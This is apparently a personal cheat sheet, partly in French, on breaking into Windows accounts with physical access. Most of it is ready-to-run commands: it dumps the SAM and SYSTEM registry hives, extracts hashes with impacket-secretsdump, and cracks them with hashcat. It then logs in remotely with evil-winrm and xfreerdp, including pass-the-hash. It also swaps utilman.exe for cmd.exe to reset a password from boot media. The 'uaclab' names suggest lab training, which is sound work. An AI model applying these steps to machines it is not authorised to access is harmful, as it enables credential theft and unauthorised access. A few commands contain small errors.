# Windows password cracking

## When you have physical access to the computer

### L'ordinateur est allumé et l'utilisateur s'est authentifié

Premièrement, on a besoin de copier le hash de son mot de passe qui se trouve être enregistré sur deux fichiers différents:

```
reg save HKLM\sam ./sam.save
reg save HKLM\system ./system.save
```

Ouvrir l'explorateur des fichiers pour copier ces fichiers sur une clé USB.
```
explorer .
```
//open current directory to find these files

Pour accéder au hash sur Linux, on a besoin d'exécuter la commande ci-dessous:

```
impacket-secretsdump -sam sam.save -system system.save LOCAL
```

Enregistrer le hash dans un autre fichier. ex: uaclabhash.txt

Generate or use an existing wordlist
ex: wordlist uaclab.txt

Now you will need this command 

``` sudo hashcat -m 1000 hash.txt wordlist.txt ```

If the password is in the wordlist, boom. cracked and you'll see the password.
If not, try to generate another wordlist with other data found in the gathering information phase.

Une fois on a trouvé le mot de passe, il y a un certain nombre d'outils pour se connecter à cet ordi en distance.

https://github.com/Hackplayers/evil-winrm#Remote-path-completion

Ex: ``` evil-winrm -i @ip_address -u username -p password ```

Pour que cette commande fonctionne, il y a deux opérations à effectuer, **activer le service WinRM** qui est désactivé par défaut et l'utilisateur doit être ajouté au groupe **Utilisateurs de gestion à distance** 

**Activer le service WinRM**
1. Exécuter PowerShell comme Administrateur
2. Taper la commande `Enable-PSRemoting -Force`
3. Vérifier si le service est opérationel avec la commande `Get-Service WinRM`

Ajouter l'utilisateur au groupe **Utilisateurs de gestion à distance** 
1. Click droit sur **Ce PC** > **Gérer**
2. Click sur **Utilisateurs et groupes locaux** > **Groupes**
3. Clic droit sur **Utilisateurs de gestion à distance** > **Propriétés**
4. Clic sur **Ajouter**: Entrer le nom de l'utilisateur puis cliquer sur le bouton **Vérifier nom** pour s'assurer que c'est correctement écrit, puis sur OK.

On peut également se connecter en utilisant directement le Hash qu'on a obtenu avec l'option -H de la commande précédente et spécifiant le hash comme suit: 

``` 
evil-winrm -i @ip -u username -H hash
```

## Remote Desktop Protocol
Encore plus intéressant que l'accès à PowerShell, le protocole RDP permet d'accéder à l'interface Graphique directement. 
Pour cela, nous avons besoin d'utiliser l'outils xfreerdb

Si ce n'est pas encore installé, vous pouvez l'installer avec la commande 

``` 
sudo apt install freerdp3-x11
```

Prérequis: Ajouter l'utilisateur pour lequel on a obtenu les identifiants au groupe RDP
Procédure:
1. Paramètres > Système > Bureau à distance
2. Activer le service
3. Puis en bas sur cette fenêtre, cliquer sur **Sélectionner des utilisateurs qui peuvent accéder à distance à ce PC**
4. Ajouter votre utilisateur

Commande 

``` 
xfreerdp3 /v:@ip_address /u:username /p:password'
```

ou avec le hash

``` 
xfreerdp3 /v:@ip_address /u:username /pth:hash
```

Other tools

### L'ordinateur n'est pas allumé

Cette procédure est basé sur la reinitialisation du mot de passe de l'utilisateur. Ici, le risque d'effacement du mot de passe de l'utilisateur est acceptable. La méthode est basé sur le remplacement du programme utilman.exe par cmd.exe et les deux se trouvent dans le repertoire Windows\System32. Pour y arriver, nous avons besoin d'un disque d'installation du système ou une clé bootable avec Windows.

Renomer utilman.exe pour le besoin de backup

```
ren utilman.exe utilman2.exe
```
Copier le cmd.exe dans utilman.exe

```
copy cmd.exe utilman.exe
```
Après cette étape, on annule l'installation. Maintenant, le bouton "Ease of Access" (Option d'ergonomie) déclenche l'ouverture du cmd.exe.

La commande `whoami` nous permet de confirmer que nous sommes bien connecté comme super utilisateur.
Pour afficher la liste des utilisateurs, on utilise la commande suivante:

```
net user
```
Une fois on a ciblé le compte d'utilisateur pour lequel réinitialiser le mot de passe, on exécute la commande suivante:

```
net user account_name *
```

> Si le nom du compte constitue plus d'un mot ou contient des caractères spéciaux, il faut l'entourer des guillemets.

Après avoir fini l'exploit, il faut restaurer utilman.exe dans son état d'origine à partir 

On supprime utilman.exe puis on le restaure à partir de la copie qu'on a réalisé (utilman2.exe)

```
del utilman
ren utilman2.exe utilman.exe
```
